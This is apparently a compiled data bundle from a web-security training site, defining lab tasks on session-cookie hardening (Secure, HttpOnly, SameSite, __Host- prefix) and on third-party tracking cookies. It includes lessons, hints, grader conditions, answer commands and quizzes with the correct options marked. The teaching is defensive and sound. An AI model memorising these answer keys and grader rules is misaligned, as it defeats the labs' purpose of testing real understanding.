stranger"},{id:"strict",title:'Now the other extreme, `"Strict"`. Restart, sign in, open `https://gifts.example/`, and use its link to the portal. You are not signed in there',type:"simulated_state",condition:"heldLike(/^GET https:\\/\\/bridge\\.harbourline\\.lab\\/ bridge_sid => SameSite=Strict/)",see:{t:"SameSite: who started the request?",id:"s-samesite-who-started-the-request"},near:[{k:"if",cond:"cook(bridge_sid, sameSite == Strict)",html:"The cookie is ready. Go to <code>https://gifts.example/</code> and click its link. If you type the address of the portal yourself, it does not count as foreign."},{k:"if",cond:"setting(bridge, SESSION_COOKIE_SAMESITE == Strict)",html:"Now sign in again."}],hints:["<code>SESSION_COOKIE_SAMESITE = &quot;Strict&quot;</code>, restart, sign in.","Open <code>https://gifts.example/</code>, and click the link <code>Open your staff portal</code>.","In <code>Network</code>, click the first request, then <code>Cookies</code>: it was held back."],learnHtml:"Strict is the other end. The cookie is sent only if the request begins on our own site. Even a normal link from outside counts as foreign. The visitor lands on the sign-in page, although he is signed in.",answer:{cmds:[`sudo sed -i 's/^SESSION_COOKIE_SAMESITE.*/SESSION_COOKIE_SAMESITE = "Strict"/' /srv/bridge/settings.py`,"sudo systemctl restart bridge"]},titleHtml:"Now the other extreme, <code>&quot;Strict&quot;</code>. Restart, sign in, open <code>https://gifts.example/</code>, and use its link to the portal. You are not signed in there"},{id:"lax",title:'The golden middle: `"Lax"`. Restart, sign in, and use the link of the stranger again. Now it works, and the picture still knows nothing',type:"simulated_state",condition:"setting(bridge, SESSION_COOKIE_SAMESITE == Lax) && sinceRawLike(strict, /^GET \\/ [\\s\\S]*referer: ?https:\\/\\/gifts\\.example\\/[\\s\\S]*\\ncookie: ?[^\\n]*bridge_sid=/i)",see:{t:"SameSite: who started the request?",id:"s-samesite-who-started-the-request"},near:[{k:"if",cond:"cook(bridge_sid, sameSite == Lax)",html:"Ready. Now click the link on <code>https://gifts.example/</code>."},{k:"if",cond:"setting(bridge, SESSION_COOKIE_SAMESITE == Lax)",html:"Now sign in again."}],hints:["<code>SESSION_COOKIE_SAMESITE = &quot;Lax&quot;</code>, restart, sign in.","Open <code>https://gifts.example/</code> again, and click the link.","You are in the portal, with your name. And the badge on the page of the stranger said <code>nobody</code>."],learnHtml:"Lax lets you travel. If you click a link, the address bar changes, and you see where you are. So the cookie may come along. A picture or a hidden form of a stranger still gets nothing.",answer:{cmds:[`sudo sed -i 's/^SESSION_COOKIE_SAMESITE.*/SESSION_COOKIE_SAMESITE = "Lax"/' /srv/bridge/settings.py`,"sudo systemctl restart bridge"]},titleHtml:"The golden middle: <code>&quot;Lax&quot;</code>. Restart, sign in, and use the link of the stranger again. Now it works, and the picture still knows nothing"},{id:"prefix",title:"Give the cookie a name that is a promise: `__Host-bridge_sid`. Restart, and sign in",type:"simulated_state",condition:"cook(__Host-bridge_sid)",see:{t:"Names that are a promise",id:"s-names-that-are-a-promise"},near:[{k:"if",cond:"refusedLike(/__Host-/)",html:"The browser refused it. Read the reason in <code>Network</code>, tab <code>Cookies</code> of the request <code>login</code>."},{k:"if",cond:"setting(bridge, SESSION_COOKIE_NAME == __Host-bridge_sid)",html:"The service uses the new name. Now sign in again."}],hints:["The setting is <code>SESSION_COOKIE_NAME</code>. Two underscores in front, and a big H.","<code>SESSION_COOKIE_NAME = &quot;__Host-bridge_sid&quot;</code>, restart, sign in.","It works, because you already have <code>Secure</code> and <code>Path=/</code>, and no <code>Domain</code>."],learnHtml:"The server never sees the rules of a cookie, only its name. With this prefix, the name itself proves the rules, because the browser refuses every cookie that does not keep them.",answer:{cmds:[`sudo sed -i 's/^SESSION_COOKIE_NAME.*/SESSION_COOKIE_NAME = "__Host-bridge_sid"/' /srv/bridge/settings.py`,"sudo systemctl restart bridge"]},titleHtml:"Give the cookie a name that is a promise: <code>__Host-bridge_sid</code>. Restart, and sign in"},{id:"broken",title:'Test the promise: set `SESSION_COOKIE_DOMAIN` to `"harbourline.lab"`, restart, and try to sign in. The browser refuses the cookie',type:"simulated_state",condition:"refusedLike(/^__Host-.*prefix __Host-/i)",see:{t:"Names that are a promise",id:"s-names-that-are-a-promise"},near:[{k:"if",cond:"setting(bridge, SESSION_COOKIE_DOMAIN == harbourline.lab)",html:"The setting is active. Now try to sign in."}],hints:["<code>SESSION_COOKIE_DOMAIN = &quot;harbourline.lab&quot;</code>, restart, sign in.","You land on the sign-in page again and again, because no cookie is stored.","In <code>Network</code>, click the request <code>login</code> with the method POST, tab <code>Cookies</code>. Switch on <code>Keep log</code> if the list is empty."],learnHtml:"One day a colleague wants to share the session with another host, and writes a domain into the settings. With a normal name, nobody would notice that the cookie is now open for the whole company. This name does not allow it.",answer:{cmds:[`sudo sed -i 's/^SESSION_COOKIE_DOMAIN.*/SESSION_COOKIE_DOMAIN = "harbourline.lab"/' /srv/bridge/settings.py`,"sudo systemctl restart bridge"]},titleHtml:"Test the promise: set <code>SESSION_COOKIE_DOMAIN</code> to <code>&quot;harbourline.lab&quot;</code>, restart, and try to sign in. The browser refuses the cookie"},{id:"back",title:"Set the domain back to `None`, restart, and sign in. The portal works, and its cookie is as safe as it can be",type:"simulated_state",condition:"setting(bridge, SESSION_COOKIE_DOMAIN == None) && sinceRawLike(broken, /^POST \\/login [\\s\\S]*=>\\n[\\s\\S]*\\nset-cookie: ?__Host-bridge_sid=(?![^\\n]*domain)[^\\n]*secure/i) && cook(__Host-bridge_sid)",see:{t:"Changing the settings of the portal",id:"s-changing-the-settings-of-the-portal"},near:[{k:"if",cond:'has(/srv/bridge/settings.py, /^SESSION_COOKIE_DOMAIN\\s*=\\s*"None"/m)',html:"With quotes, this is a domain with the name None. Take the quotes away."},{k:"if",cond:"setting(bridge, SESSION_COOKIE_DOMAIN == None)",html:"The setting is right. Sign in once more."}],hints:["<code>None</code> without quotes means: no domain.","<code>SESSION_COOKIE_DOMAIN = None</code>, restart, sign in.","With <code>curl -i</code> and the command of the first task, you see the whole line once more."],learnHtml:"Now put it right again. Compare the result with the best line in the lesson: prefix, Path, Secure, HttpOnly, SameSite. This is what you should find in every portal that you look after.",answer:{cmds:["sudo sed -i 's/^SESSION_COOKIE_DOMAIN.*/SESSION_COOKIE_DOMAIN = None/' /srv/bridge/settings.py","sudo systemctl restart bridge"]},titleHtml:"Set the domain back to <code>None</code>, restart, and sign in. The portal works, and its cookie is as safe as it can be"}],flags:[],quiz:[{id:"q1",prompt:"A foreign script runs on your page because of a mistake (XSS). What does `HttpOnly` prevent?",options:["That the script changes the text of the page","That the script runs at all","That the script reads the cookie","That the script sends requests in your name"],correct:2,explanation:"The script cannot take the cookie home. But while the page is open, it can still send requests, and the browser adds the cookie by itself. So the mistake must be repaired, too.",promptHtml:"A foreign script runs on your page because of a mistake (XSS). What does <code>HttpOnly</code> prevent?",optionsHtml:["That the script changes the text of the page","That the script runs at all","That the script reads the cookie","That the script sends requests in your name"],explHtml:"The script cannot take the cookie home. But while the page is open, it can still send requests, and the browser adds the cookie by itself. So the mistake must be repaired, too."},{id:"q2",prompt:"You click a link in an email to a shop where you are signed in. The cookie has `SameSite=Lax`. What happens?",options:["You must sign in again, because the link came from outside the shop","The browser asks you which cookie to send","The shop knows you only over http","The shop knows you, because you travel there with a GET"],correct:3,explanation:"Lax sends the cookie when you travel to the site yourself with a safe method such as GET. It is not sent with pictures, frames, scripts or foreign forms that use POST.",promptHtml:"You click a link in an email to a shop where you are signed in. The cookie has <code>SameSite=Lax</code>. What happens?",optionsHtml:["You must sign in again, because the link came from outside the shop","The browser asks you which cookie to send","The shop knows you only over http","The shop knows you, because you travel there with a GET"],explHtml:"Lax sends the cookie when you travel to the site yourself with a safe method such as GET. It is not sent with pictures, frames, scripts or foreign forms that use POST."},{id:"q3",prompt:"Which line is refused by the browser?",options:["`__Host-id=7; Path=/; Secure`","`id=7; HttpOnly`","`__Host-id=7; Path=/; Secure; Domain=quay.example`","`__Secure-id=7; Path=/shop; Secure`"],correct:2,explanation:"`__Host-` needs Secure, Path=/ and no Domain. So the browser knows for sure that exactly this host has set it.",promptHtml:"Which line is refused by the browser?",optionsHtml:["<code>__Host-id=7; Path=/; Secure</code>","<code>id=7; HttpOnly</code>","<code>__Host-id=7; Path=/; Secure; Domain=quay.example</code>","<code>__Secure-id=7; Path=/shop; Secure</code>"],explHtml:"<code>__Host-</code> needs Secure, Path=/ and no Domain. So the browser knows for sure that exactly this host has set it."},{id:"q4",prompt:"What must stand next to `SameSite=None`?",options:["`Secure`","`HttpOnly`","`Domain`","`Max-Age=0`"],correct:0,explanation:"Without `Secure`, browsers refuse the cookie. If a cookie may travel with requests from everywhere, then at least encrypted.",promptHtml:"What must stand next to <code>SameSite=None</code>?",optionsHtml:["<code>Secure</code>","<code>HttpOnly</code>","<code>Domain</code>","<code>Max-Age=0</code>"],explHtml:"Without <code>Secure</code>, browsers refuse the cookie. If a cookie may travel with requests from everywhere, then at least encrypted."},{id:"q5",prompt:"You switched on `Secure`, and restarted the service. Mary still has yesterday's cookie. What about her?",options:["Her cookie is changed by the restart","Her old cookie stays unprotected until she gets a new one","Her cookie is refused by the server at once","Her browser asks the server for the new rules"],correct:1,explanation:"The rules travel with the cookie, once. After such a change, end the old sessions, so that everybody signs in again.",promptHtml:"You switched on <code>Secure</code>, and restarted the service. Mary still has yesterday&#39;s cookie. What about her?",optionsHtml:["Her cookie is changed by the restart","Her old cookie stays unprotected until she gets a new one","Her cookie is refused by the server at once","Her browser asks the server for the new rules"],explHtml:"The rules travel with the cookie, once. After such a change, end the old sessions, so that everybody signs in again."}],groups:[{title:"How bad is it?",checks:["look","plain","script"]},{title:"Only over https, not for scripts",checks:["secure","safe","httponly","blind"]},{title:"Requests from other sites",checks:["default","none","strict","lax"]},{title:"A name that is a promise",checks:["prefix","broken","back"]}],walk:`<ol>
<li>Run the command from the task. Read the line <code>set-cookie</code>.</li>
<li>Sign in at <code>https://bridge.harbourline.lab/login</code>. Then open <code>http://bridge.harbourline.lab/</code>.</li>
<li><code>DevTools</code>, <code>Console</code>: <code>document.cookie</code></li>
<li><code>SESSION_COOKIE_SECURE = True</code>, then <code>sudo systemctl restart bridge</code>.</li>
<li>Sign in over https, then open the http address.</li>
<li><code>SESSION_COOKIE_HTTPONLY = True</code>, restart, sign in.</li>
<li>Console: <code>document.cookie</code></li>
<li>Open <code>https://gifts.example/</code>. <code>Network</code>, <code>badge.svg</code>, <code>Cookies</code>.</li>
<li><code>SESSION_COOKIE_SAMESITE = &quot;None&quot;</code>, restart, sign in, open the page of the stranger.</li>
<li>The same with <code>&quot;Strict&quot;</code>. Then click the link of the stranger.</li>
<li>The same with <code>&quot;Lax&quot;</code>.</li>
<li><code>SESSION_COOKIE_NAME = &quot;__Host-bridge_sid&quot;</code>, restart, sign in.</li>
<li><code>SESSION_COOKIE_DOMAIN = &quot;harbourline.lab&quot;</code>, restart, sign in.</li>
<li><code>SESSION_COOKIE_DOMAIN = None</code>, restart, sign in.</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>What <code>Secure</code>, <code>HttpOnly</code> and <code>SameSite</code> do, and against whom</li>
<li>The difference between <code>Strict</code>, <code>Lax</code> and <code>None</code></li>
<li>What the prefixes <code>__Host-</code> and <code>__Secure-</code> promise</li>
<li>How to change the settings of a service, and how to prove that it worked</li>
</ul>
<h2 id="s-why-this-one-cookie-matters">Why this one cookie matters</h2>
<p>After you sign in, the portal gives you a cookie with a long random number. From now on, this number <strong>is</strong> you. The portal asks for no password any more. Whoever has the number is signed in as you.</p>
<p>So three questions decide how safe you are: who can read it on the way, who can read it in the browser, and who can make your browser send it?</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Danger</th>
<th>Attribute</th>
</tr>
</thead>
<tbody><tr>
<td>Somebody listens in the Wi-Fi</td>
<td><code>Secure</code></td>
</tr>
<tr>
<td>A foreign script runs on the page</td>
<td><code>HttpOnly</code></td>
</tr>
<tr>
<td>Another site sends requests with your cookie</td>
<td><code>SameSite</code></td>
</tr>
<tr>
<td>A neighbour host overwrites the cookie</td>
<td>Prefix <code>__Host-</code></td>
</tr>
</tbody></table></div>
<h2 id="s-secure-only-over-https">Secure: only over https</h2>
<p>Without <code>Secure</code>, the browser adds the cookie also to <code>http://</code> requests. One old link, or one address typed without <code>https://</code>, is enough. An attacker in the same network can even cause such a request.</p>
<p>With <code>Secure</code>, the cookie goes only over https. And a page over http cannot set such a cookie, or overwrite it.</p>
<p><code>Secure</code> does not encrypt the cookie on your computer. It only chooses the way. Use it together with the redirect to https and with HSTS, from the module &quot;HTTP in depth&quot;.</p>
<h2 id="s-httponly-not-for-scripts">HttpOnly: not for scripts</h2>
<p>JavaScript can read cookies with <code>document.cookie</code>, and set them, too. That is useful for a language setting. For the session it is a danger: if somebody manages to put a script into your page (<strong>cross-site scripting</strong>, XSS), one line sends the cookie to a stranger.</p>
<p>With <code>HttpOnly</code>, the browser hides the cookie from all scripts. It still sends it with each request. A script also cannot overwrite it.</p>
<p>Microsoft brought this word into Internet Explorer 6 with Service Pack 1, in September 2002, and the other browsers followed. One of its fathers, Michael Howard, wrote at once that it does not solve the problem. It only makes some attacks harder. The script still runs, and can still press buttons in your name. But it cannot carry your session home and use it for days.</p>
<h2 id="s-samesite-who-started-the-request">SameSite: who started the request?</h2>
<p>A page can contain things from other places. A page of a stranger may contain a picture from your portal, or a form that is sent to your portal. By the old rules, your browser added your cookie each time. <code>SameSite</code> changes this.</p>
<p>A <strong>site</strong> is the part of the name that one owner has registered, together with <code>https</code>. <code>bridge.harbourline.lab</code> and <code>shop.harbourline.lab</code> are the same site. <code>gifts.example</code> is another one. More about it in the lab &quot;The same-origin policy&quot;.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>The request comes from</th>
<th><code>Strict</code></th>
<th><code>Lax</code></th>
<th><code>None</code></th>
</tr>
</thead>
<tbody><tr>
<td>The own site</td>
<td>Sent</td>
<td>Sent</td>
<td>Sent</td>
</tr>
<tr>
<td>A link on another site (you travel there, GET)</td>
<td><strong>Not sent</strong></td>
<td>Sent</td>
<td>Sent</td>
</tr>
<tr>
<td>A form on another site, POST</td>
<td>Not sent</td>
<td><strong>Not sent</strong></td>
<td>Sent</td>
</tr>
<tr>
<td>A picture, a frame, a script request on another site</td>
<td>Not sent</td>
<td><strong>Not sent</strong></td>
<td>Sent</td>
</tr>
</tbody></table></div>
<ul>
<li><strong><code>Lax</code></strong> is a good value for a session. Links from emails and from the search work.</li>
<li><strong><code>Strict</code></strong> is the safest. But after a click on a link from outside, you seem to be signed out, until you click once more inside the site. Good for a bank or an admin page.</li>
<li><strong><code>None</code></strong> switches the protection off. It is needed only if your page must work inside the pages of others, for example a chat window or a payment. It is valid only together with <code>Secure</code>.</li>
</ul>
<p>If nothing is written, Chrome and the browsers built on it use <code>Lax</code>. There is a small gap: a cookie that is younger than two minutes is sent with a foreign POST, so that old sign-in services do not break. Firefox and Safari have not made this their default. So never rely on it. Write it down.</p>
<p><code>SameSite</code> is one layer against <strong>CSRF</strong>, forged requests. A later lab is only about this.</p>
<h2 id="s-names-that-are-a-promise">Names that are a promise</h2>
<p>The server gets only <code>Cookie: id=7</code>. It cannot see who set this cookie, or with which rules. A forgotten test host next door could have set it with <code>Domain=harbourline.lab</code>.</p>
<p>So there are names with a rule inside. The browser checks them when the cookie is set:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Prefix</th>
<th>The browser accepts it only if</th>
</tr>
</thead>
<tbody><tr>
<td><code>__Secure-</code></td>
<td>It has <code>Secure</code>, and came over https</td>
</tr>
<tr>
<td><code>__Host-</code></td>
<td>The same, and <code>Path=/</code>, and <strong>no</strong> <code>Domain</code></td>
</tr>
</tbody></table></div>
<p>If the server receives <code>__Host-bridge_sid</code>, it knows: exactly this host has set it, over https. The two underscores and the big letters belong to the name.</p>
<p>The best line for a session cookie today:</p>
<pre><code>Set-Cookie: __Host-id=4f1c...; Path=/; Secure; HttpOnly; SameSite=Lax
</code></pre>
<h2 id="s-changing-the-settings-of-the-portal">Changing the settings of the portal</h2>
<p>Nobody writes these lines by hand. The framework does it, and you find switches in its settings. Bridge uses a Python file with the names of the framework <strong>Django</strong>:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Setting</th>
<th>Values</th>
</tr>
</thead>
<tbody><tr>
<td><code>SESSION_COOKIE_NAME</code></td>
<td><code>&quot;bridge_sid&quot;</code></td>
</tr>
<tr>
<td><code>SESSION_COOKIE_SECURE</code></td>
<td><code>True</code> or <code>False</code></td>
</tr>
<tr>
<td><code>SESSION_COOKIE_HTTPONLY</code></td>
<td><code>True</code> or <code>False</code></td>
</tr>
<tr>
<td><code>SESSION_COOKIE_SAMESITE</code></td>
<td><code>&quot;Strict&quot;</code>, <code>&quot;Lax&quot;</code>, <code>&quot;None&quot;</code>, or <code>False</code> for nothing</td>
</tr>
<tr>
<td><code>SESSION_COOKIE_DOMAIN</code></td>
<td><code>None</code>, or <code>&quot;harbourline.lab&quot;</code></td>
</tr>
<tr>
<td><code>SESSION_COOKIE_AGE</code></td>
<td>Seconds, for example <code>28800</code></td>
</tr>
</tbody></table></div>
<p>Careful with the spelling: <code>True</code>, <code>False</code> and <code>None</code> begin with a big letter. <code>&quot;None&quot;</code> with quotes is the SameSite value, <code>None</code> without quotes means &quot;nothing&quot;.</p>
<p>Three steps, each time:</p>
<ol>
<li><code>sudo nano /srv/bridge/settings.py</code></li>
<li><code>sudo systemctl restart bridge</code></li>
<li><strong>Sign in again.</strong> The rules come with a new cookie. The old one keeps the old rules.</li>
</ol>
<p>If the portal answers with 502 afterwards, there is a mistake in the file. <code>systemctl status bridge</code> and <code>journalctl -u bridge -n 20</code> show the line.</p>
<p>Other frameworks have the same switches: <code>session.cookie_secure</code> in the <code>php.ini</code> of PHP, or <code>cookie: { secure: true }</code> in Express for Node.js.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html" target="_blank" rel="noopener noreferrer">Session Management Cheat Sheet, OWASP</a></li>
<li><a href="https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Set-Cookie" target="_blank" rel="noopener noreferrer">Set-Cookie, MDN</a></li>
<li><a href="https://learn.microsoft.com/en-us/previous-versions/ms972826%28v=msdn.10%29" target="_blank" rel="noopener noreferrer">Michael Howard on HttpOnly, October 2002</a></li>
<li><a href="https://docs.djangoproject.com/en/stable/ref/settings/#sessions" target="_blank" rel="noopener noreferrer">The session settings of Django</a></li>
</ul>
`,module:"15-cookies"},{schema_version:1,id:"04-third-party-cookies",title:"Third-party cookies and tracking",summary:"A newspaper, a cooking page and a tide table do not know each other. Still, somebody who sits on all three knows what you read. Look at your own file, block the cookies, and find out what breaks and what goes on.",track:"core",difficulty:"beginner",estimated_minutes:45,tags:["cookies","tracking","privacy","third-party","partitioned","chips","devtools"],objectives:["Tell first and third party apart","Explain how an advertising company follows a browser","Block third-party cookies and see what else breaks","Say what a partitioned cookie is","Name ways of tracking without cookies"],standards:{rfc:["RFC 6265","draft-ietf-httpbis-rfc6265bis"],cwe:["CWE-359"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["web","cookies"],apps:["tide","terminal","lens","files","guide"],open:["tide"],banner:!1,notify:{title:"From Lily: how do they know?",body:"I looked at a recipe for fish pie. Then I opened the newspaper, and it wanted to sell me fish knives! I never told the newspaper about the pie. Can you find out who talks to whom? The addresses are on the start page of Tidebrowser.",icon:"tide"},web:{sites:["times","kitchen","tides","adwave","chat"]}},checks:[{id:"visit",title:"Open `https://harbour-times.example/storm`. In the panel `Network`: which **foreign** host gets a request, too?",type:"answer_submitted",prompt:"Host",accept:["pixel.adwave.example","https://pixel.adwave.example"],see:{t:"First party and third party",id:"s-first-party-and-third-party"},near:[{k:"ans",v:"harbour-times.example",html:"This is the newspaper itself, the first party. Which request goes to another host?"},{k:"ans",v:"adwave.example",html:"Almost. Write the whole name of the host."}],hints:["Open <code>https://harbour-times.example/storm</code>, and then the <code>DevTools</code>, <code>Network</code>. Reload if the list is empty.","Hold the mouse over a name, or click it, to see the whole address. The advertisement at the bottom of the page comes from somewhere else.","The host of <code>ad.svg</code> is <strong>pixel.adwave.example</strong>."],learnHtml:"You open one page of a newspaper. The browser fetches more than one file for it, and not all of them come from the newspaper. The panel Network lists every request with its host.",answer:{v:"pixel.adwave.example"},titleHtml:"Open <code>https://harbour-times.example/storm</code>. In the panel <code>Network</code>: which <strong>foreign</strong> host gets a request, too?"},{id:"uid",title:"This host has put a cookie into your browser. What is its name?",type:"answer_submitted",prompt:"Name",accept:["aw_uid"],see:{t:"How the tracking works",id:"s-how-the-tracking-works"},near:[{k:"ans",v:"reader",html:"This one belongs to the newspaper. Look at the request <code>ad.svg</code>."}],hints:["Click <code>ad.svg</code> in the panel <code>Network</code>, and choose the tab <code>Cookies</code>.","Read the line under <code>Set by the server</code>, or the line under <code>Sent</code> if you were here before.","The name is <strong>aw_uid</strong>. The value is your number."],learnHtml:"The picture is only an excuse. The important part of the answer is a header. With it, your browser gets a number, and it will show this number again.",answer:{v:"aw_uid"},titleHtml:"This host has put a cookie into your browser. What is its name?"},{id:"none",title:"Which value has its `SameSite`, so that it may travel inside the pages of others?",type:"answer_submitted",prompt:"Value",accept:["None","SameSite=None"],see:{t:"First party and third party",id:"s-first-party-and-third-party"},near:[{k:"ans",v:"lax",html:"With Lax, the browser would not send it from the page of the newspaper."},{k:"ans",v:"secure",html:"This is another attribute. What stands behind <code>SameSite=</code>?"}],hints:["Read the end of the same line.","It has <code>Secure</code>, <code>HttpOnly</code> and <code>SameSite</code>.","The value is <strong>None</strong>."],learnHtml:"A normal cookie would stay at home here, because the page belongs to somebody else. This one has the attribute that opens the door. You have seen it in the last lab.",answer:{v:"None"},titleHtml:"Which value has its <code>SameSite</code>, so that it may travel inside the pages of others?"},{id:"own",title:"The newspaper has a cookie of its own. It counts your free articles. What is its name?",type:"answer_submitted",prompt:"Name",accept:["reader"],see:{t:"First party and third party",id:"s-first-party-and-third-party"},near:[{k:"ans",v:"aw_uid",html:"This one belongs to the advertising company. Look at the column <code>Domain</code>."}],hints:["Click the first request of the list, <code>storm</code>, and choose the tab <code>Cookies</code>.","It is also in <code>Storage</code>. The column <code>Domain</code> tells you who owns a cookie.","Its name is <strong>reader</strong>."],learnHtml:"Not every cookie is there to follow you. The newspaper counts how many free articles you have read. Only the newspaper gets this cookie back. It is first-party.",answer:{v:"reader"},titleHtml:"The newspaper has a cookie of its own. It counts your free articles. What is its name?"},{id:"collect",title:"Now live a little: open `https://sea-kitchen.example/fish-pie` and `https://tide-table.example/today`. Then read your file at `https://pixel.adwave.example/me`",type:"simulated_state",condition:"sincegot(own, https://pixel.adwave.example/ad.svg?site=sea-kitchen.example, aw_uid) && sincegot(own, https://pixel.adwave.example/ad.svg?site=tide-table.example, aw_uid) && sincegot(own, https://pixel.adwave.example/me, aw_uid)",see:{t:"How the tracking works",id:"s-how-the-tracking-works"},near:[{k:"if",cond:"sincegot(own, https://pixel.adwave.example/ad.svg?site=tide-table.example, aw_uid)",html:"Adwave has seen you there. Now open <code>https://pixel.adwave.example/me</code>."},{k:"if",cond:"sincegot(own, https://pixel.adwave.example/ad.svg?site=sea-kitchen.example, aw_uid)",html:"The pie is in your file. Next: <code>https://tide-table.example/today</code>."},{k:"if",cond:"tide.third == block",html:"The third-party cookies are blocked already. Allow them again in the menu for this task."}],hints:["Open <code>https://sea-kitchen.example/fish-pie</code>. Wait for the picture at the bottom.","Then <code>https://tide-table.example/today</code>.","Then <code>https://pixel.adwave.example/me</code>. Open the newspaper once more afterwards: it has a new advertisement."],learnHtml:"Three sites, three owners. Visit all of them, and then look into the file that a fourth company has written about you. In real life, you cannot open such a page so easily.",answer:{steps:["Then <code>https://pixel.adwave.example/me</code>.","Open the newspaper once more afterwards: it has a new advertisement."]},titleHtml:"Now live a little: open <code>https://sea-kitchen.example/fish-pie</code> and <code>https://tide-table.example/today</code>. Then read your file at <code>https://pixel.adwave.example/me</code>"},{id:"field",title:"Look at the address of the advertisement on the cooking page. Which field of the query tells Adwave **which page** you read?",type:"answer_submitted",prompt:"Name of the field",accept:["page","page=","&page"],see:{t:"How the tracking works",id:"s-how-the-tracking-works"},near:[{k:"ans",v:"site",html:"This one tells which site. Which field tells the page?"},{k:"ans",v:"referer",html:"This is a header, and it holds only the name of the site. Look into the address of the picture."}],hints:["Open the fish pie, and click <code>ad.svg</code> in the panel <code>Network</code>. The tab <code>Payload</code> shows the query.","There are two fields. One is the site.","The other one is <strong>page</strong>, with the value <code>/fish-pie</code>."],learnHtml:"The browser tells Adwave only on which site you are. The path is not in the <code>Referer</code>. But the cooking page wants to earn money, so it says the rest by itself.",answer:{v:"page"},titleHtml:"Look at the address of the advertisement on the cooking page. Which field of the query tells Adwave <strong>which page</strong> you read?"},{id:"block",title:"Defend yourself: in the menu of Tidebrowser, choose `Block third-party cookies`, and clear all cookies. Open the newspaper again. The browser refuses the cookie of Adwave",type:"simulated_state",condition:"refusedLike(/^aw_uid=.*third-party/i)",see:{t:"Blocking third-party cookies",id:"s-blocking-third-party-cookies"},near:[{k:"if",cond:"tide.third == block",html:"The block is on. Now open or reload the newspaper."},{k:"if",cond:"tide.cookiescleared",html:"The cookies are gone. Now switch the block on, in the same menu."}],hints:["The menu of Tidebrowser (three dots): <code>Block third-party cookies</code>, and then <code>Clear all cookies and site data</code>.","Open <code>https://harbour-times.example/storm</code>.","<code>Network</code>, <code>ad.svg</code>, tab <code>Cookies</code>: Refused, this browser blocks third-party cookies."],learnHtml:"Now switch it off. The advertisement still appears, because the request still goes out. But the browser takes no number from a stranger any more, and shows none.",answer:{steps:["<code>Network</code>, <code>ad.svg</code>, tab <code>Cookies</code>: Refused, this browser blocks third-party cookies."]},titleHtml:"Defend yourself: in the menu of Tidebrowser, choose <code>Block third-party cookies</code>, and clear all cookies. Open the newspaper again. The browser refuses the cookie of Adwave"},{id:"still",title:"Open `https://pixel.adwave.example/me` once more. You are new for them. But which of your data do they still see with every advertisement?",detail:"It stands in the last sentence of the page",type:"answer_submitted",prompt:"Two words",accept:["IP address","the address","address","ip","my ip address","your ip address","/address/"],see:{t:"Tracking without cookies",id:"s-tracking-without-cookies"},near:[{k:"ans",v:"cookie",html:"There is none any more. Read the last sentence of the page."},{k:"ans",v:"name",html:"They never had it. What stands at the end of the last sentence?"}],hints:["Open <code>https://pixel.adwave.example/me</code>, and read the last sentence.","In the last hour we delivered advertisements to the ...","They still see your <strong>IP address</strong>. A whole house or office shares it, so it is not exact, but it is a beginning."],learnHtml:"The page of Adwave does not find a number, so for them you are new. That is a success. But read to the end. Something came along with every request, and no cookie switch can change it.",answer:{v:"IP address"},titleHtml:"Open <code>https://pixel.adwave.example/me</code> once more. You are new for them. But which of your data do they still see with every advertisement?",detailHtml:"It stands in the last sentence of the page"},{id:"chat",title:"Somebody else suffers, too: open `https://harbour-times.example/help`, and tell the chat window your name. It forgets you at once",type:"simulated_state",condition:"refusedLike(/^chat_name=.*third-party/i)",see:{t:"Blocking third-party cookies",id:"s-blocking-third-party-cookies"},near:[{k:"if",cond:"sentLike(/GET https:\\/\\/chat-dock\\.example\\/box 200/)",html:"The chat is open. Type a name into it, and press <code>Begin</code>."},{k:"if",cond:"tide.third == allow",html:"The block is off, so the chat works. Switch it on again in the menu."}],hints:["Open <code>https://harbour-times.example/help</code>.","Type a name into the small window, and press <code>Begin</code>.","It asks again: Who are you? In <code>Network</code> you see why: the cookie <code>chat_name</code> was refused."],learnHtml:"The switch does not know who is good and who is bad. The chat window on the help page belongs to another company. It needs a cookie to remember your name, and it is third-party, too.",answer:{steps:["It asks again: Who are you?","In <code>Network</code> you see why: the cookie <code>chat_name</code> was refused."]},titleHtml:"Somebody else suffers, too: open <code>https://harbour-times.example/help</code>, and tell the chat window your name. It forgets you at once"},{id:"chips",title:"The cooking page has a newer chat window. Open `https://sea-kitchen.example/help`, and tell your name there. This one remembers you, although the block is on",type:"simulated_state",condition:"cook(chat_name, part == sea-kitchen.example)",see:{t:"Partitioned: one jar per site",id:"s-partitioned-one-jar-per-site"},near:[{k:"if",cond:"cook(chat_name)",html:"There is a cookie, but not from the cooking page. Use <code>https://sea-kitchen.example/help</code>."}],hints:["Open <code>https://sea-kitchen.example/help</code>, type a name, and press <code>Begin</code>.","The chat says hello, with your name.","In <code>Network</code>, the request <code>box</code> with the method POST, tab <code>Cookies</code>: at the end stands <code>Partitioned</code>."],learnHtml:"The same chat company has a newer version. Its cookie carries one more word. With it, the browser knows: this cookie shall never leave the cooking page. So it is harmless, and it is allowed.",answer:{steps:["In <code>Network</code>, the request <code>box</code> with the method POST, tab <code>Cookies</code>: at the end stands <code>Partitioned</code>."]},titleHtml:"The cooking page has a newer chat window. Open <code>https://sea-kitchen.example/help</code>, and tell your name there. This one remembers you, although the block is on"},{id:"jars",title:"Open `https://tide-table.example/help`, with the same chat company. Does it know you? Tell it your name, too. How many cookies called `chat_name` does your browser have now?",type:"answer_submitted",prompt:"Number",accept:["2","two"],see:{t:"Partitioned: one jar per site",id:"s-partitioned-one-jar-per-site"},near:[{k:"ans",v:"1",html:"Did you tell the chat your name on <code>https://tide-table.example/help</code>, too?"},{k:"ans",v:"3",html:"The newspaper could not store one, because its chat is the old version. Count again."}],hints:["Open <code>https://tide-table.example/help</code>. It asks for your name. Tell it.","<code>Storage</code>, <code>Cookies</code>. Count the lines with <code>chat_name</code>.","There are <strong>2</strong>, one for each site."],learnHtml:"Now the test: the same company, the same browser, another site around it. If the chat knew you here, it could follow you from site to site. It does not.",answer:{v:"2"},titleHtml:"Open <code>https://tide-table.example/help</code>, with the same chat company. Does it know you? Tell it your name, too. How many cookies called 